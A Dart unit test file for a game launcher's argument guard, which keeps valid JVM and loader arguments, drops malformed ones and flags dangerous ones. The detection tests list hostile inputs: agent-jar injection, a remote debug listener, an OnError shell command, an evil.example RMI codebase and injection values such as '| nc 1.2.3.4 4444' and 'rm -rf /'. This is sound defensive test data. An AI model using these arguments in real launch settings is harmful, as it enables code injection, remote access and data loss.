import 'package:copper_launcher/domain/launch_arg_guard.dart';
import 'package:flutter_test/flutter_test.dart';

void main() {
  group('LaunchArgGuard - 合法参数零误杀', () {
    test('常见单 token JVM 参数、引号含空格值、换行/制表符/全角空格全保留', () {
      const raw =
          '-Xmx2G\t-Xms512M\n'
          '-Dfile.encoding=UTF-8\u3000'
          '-Dfoo="bar baz" '
          "-Dbar='hello world' "
          '-XX:+UseG1GC -ea '
          r'-Dpath=C:\Games\Mindustry';

      final result = LaunchArgGuard.guardJvmArgs(raw);

      expect(result.ignoredArgs, isEmpty);
      expect(result.risks, isEmpty);
      expect(result.args, [
        '-Xmx2G',
        '-Xms512M',
        '-Dfile.encoding=UTF-8',
        '-Dfoo=bar baz',
        '-Dbar=hello world',
        '-XX:+UseG1GC',
        '-ea',
        r'-Dpath=C:\Games\Mindustry',
      ]);
    });

    test('带引号的 Windows 路径含空格与反斜杠不破坏路径', () {
      const raw = r'-Dapp.home="C:\Program Files\Copper Launcher" -Dempty=';

      final result = LaunchArgGuard.guardJvmArgs(raw);

      expect(result.ignoredArgs, isEmpty);
      expect(result.risks, isEmpty);
      expect(result.args, [
        r'-Dapp.home=C:\Program Files\Copper Launcher',
        '-Dempty=',
      ]);
    });

    test('常见双 token JVM 选项完整成对保留且不误杀', () {
      const raw =
          '--add-opens java.base/java.lang=ALL-UNNAMED '
          '--add-exports java.desktop/sun.awt=ALL-UNNAMED '
          '--add-modules ALL-SYSTEM '
          '--add-reads java.base=ALL-UNNAMED '
          '-cp "C:\\a b\\one.jar;C:\\c\\two.jar" '
          '-classpath /opt/lib/a.jar:/opt/lib/b.jar '
          '-p /opt/mods '
          '--module-path /opt/more-mods';

      final result = LaunchArgGuard.guardJvmArgs(raw);

      expect(result.ignoredArgs, isEmpty);
      expect(result.risks, isEmpty);
      expect(result.args, [
        '--add-opens',
        'java.base/java.lang=ALL-UNNAMED',
        '--add-exports',
        'java.desktop/sun.awt=ALL-UNNAMED',
        '--add-modules',
        'ALL-SYSTEM',
        '--add-reads',
        'java.base=ALL-UNNAMED',
        '-cp',
        r'C:\a b\one.jar;C:\c\two.jar',
        '-classpath',
        '/opt/lib/a.jar:/opt/lib/b.jar',
        '-p',
        '/opt/mods',
        '--module-path',
        '/opt/more-mods',
      ]);
    });

    test('Copper Loader 参数按 --key value / -flag 容错保留', () {
      const raw =
          '--mixin-log core\u3000--verbose -v\n'
          '--mods-dir "C:\\My Mods\\copper" --config=prod.json';

      final result = LaunchArgGuard.guardLoaderArgs(raw);

      expect(result.ignoredArgs, isEmpty);
      expect(result.risks, isEmpty);
      expect(result.args, [
        '--mixin-log',
        'core',
        '--verbose',
        '-v',
        '--mods-dir',
        r'C:\My Mods\copper',
        '--config=prod.json',
      ]);
    });
  });

  group('LaunchArgGuard - 错误格式自动忽略', () {
    test('忽略引号未闭合与空引号片段', () {
      const raw = '-Xmx2G -Dbroken="unclosed value -ea';

      final result = LaunchArgGuard.guardJvmArgs(raw);

      expect(result.args, ['-Xmx2G']);
      expect(result.ignoredArgs, hasLength(1));
      expect(result.ignoredArgs.first.reason, contains('引号未闭合'));

      final emptyQuote = LaunchArgGuard.guardJvmArgs('-ea "" \'\' -Xmx1G');
      expect(emptyQuote.args, ['-ea', '-Xmx1G']);
      expect(emptyQuote.ignoredArgs, hasLength(2));
    });

    test('忽略 JVM 参数区孤立非 - token 与空键参数', () {
      const raw =
          '-Xmx2G strayToken -D -D= -D=val -XX: -XX:+ -XX:- -XX:=1 '
          '-Xmx -Xmx2GB - -- -X --add-opens= -ea';

      final result = LaunchArgGuard.guardJvmArgs(raw);

      expect(result.args, ['-Xmx2G', '-ea']);
      expect(result.ignoredArgs, hasLength(14));
    });

    test('忽略悬空双 token JVM 选项（缺值或紧跟另一个 - 选项）', () {
      final atEnd = LaunchArgGuard.guardJvmArgs('-Xmx2G --add-opens');
      expect(atEnd.args, ['-Xmx2G']);
      expect(atEnd.ignoredArgs, hasLength(1));
      expect(atEnd.ignoredArgs.first.arg, '--add-opens');

      final followedByFlag = LaunchArgGuard.guardJvmArgs('--add-opens -ea');
      expect(followedByFlag.args, ['-ea']);
      expect(followedByFlag.ignoredArgs, hasLength(1));
      expect(followedByFlag.ignoredArgs.first.arg, '--add-opens');
    });

    test('忽略 Loader / Bridge 中的孤立 token 与单独的 --', () {
      final loader = LaunchArgGuard.guardLoaderArgs(
        'orphan --verbose -- --=bad "unclosed',
      );
      expect(loader.args, ['--verbose']);
      expect(loader.ignoredArgs, hasLength(4));

      final bridge = LaunchArgGuard.guardBridgeArgs(
        '--angle-path /sdcard/angle -- "unclosed',
      );
      expect(bridge.args, ['--angle-path', '/sdcard/angle']);
      expect(bridge.ignoredArgs, hasLength(2));
    });
  });

  group('LaunchArgGuard - 危险参数 100% 检出', () {
    test('检出所有高危 JVM 参数', () {
      final dangerousCases = <String>[
        '-javaagent:/tmp/evil.jar',
        '-agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=*:5005',
        '-agentpath:/tmp/libevil.so',
        '-Xbootclasspath/a:/tmp/boot.jar',
        '--patch-module java.base=/tmp/patch',
        '--patch-module=java.base=/tmp/patch',
        '-XX:OnOutOfMemoryError=calc.exe',
        '-XX:OnError="cmd /c whoami"',
        '-Djava.rmi.server.codebase=http://evil.example/',
        '-Dcom.sun.jndi.rmi.object.trustURLCodebase=true',
        '-Djavax.net.ssl.trustStore=/tmp/fake.jks',
      ];

      for (final raw in dangerousCases) {
        final result = LaunchArgGuard.guardJvmArgs(raw);
        expect(
          result.risks,
          isNotEmpty,
          reason: '应当检出高危参数：$raw',
        );
      }
    });

    test('检出带命令注入特征的异常参数值', () {
      final injectionCases = <String>[
        r'-Dfoo=$(whoami)',
        '-Dfoo=`id`',
        '-Dfoo="a && calc.exe"',
        '-Dfoo="a || whoami"',
        '-Dfoo="a | nc 1.2.3.4 4444"',
        '-Dfoo="bar; rm -rf /"',
        '-Dfoo="bar >> /tmp/out"',
      ];

      for (final raw in injectionCases) {
        final result = LaunchArgGuard.guardJvmArgs(raw);
        expect(
          result.risks,
          isNotEmpty,
          reason: '应当检出命令注入特征：$raw',
        );
      }
    });

    test('安卓桥 -J 前缀高危参数与 inspectAll 汇总输出', () {
      final inspection = LaunchArgGuard.inspectAll(
        jvmParameter: '-Xmx2G badToken -javaagent:/tmp/a.jar',
        loaderArgs: '--verbose --',
        bridgeExtraArgs: '-J-agentlib:jdwp=transport=dt_socket',
      );

      expect(inspection.hasIgnored, isTrue);
      expect(inspection.allIgnored, hasLength(2));
      expect(inspection.formatIgnoredSummary(), contains('已忽略 2 项格式异常的启动参数'));

      expect(inspection.hasRisks, isTrue);
      expect(inspection.allRisks, hasLength(2));
      expect(inspection.formatRisksSummary(), contains('-javaagent:/tmp/a.jar'));
      expect(
        inspection.formatRisksSummary(),
        contains('-J-agentlib:jdwp=transport=dt_socket'),
      );
    });
  });
}
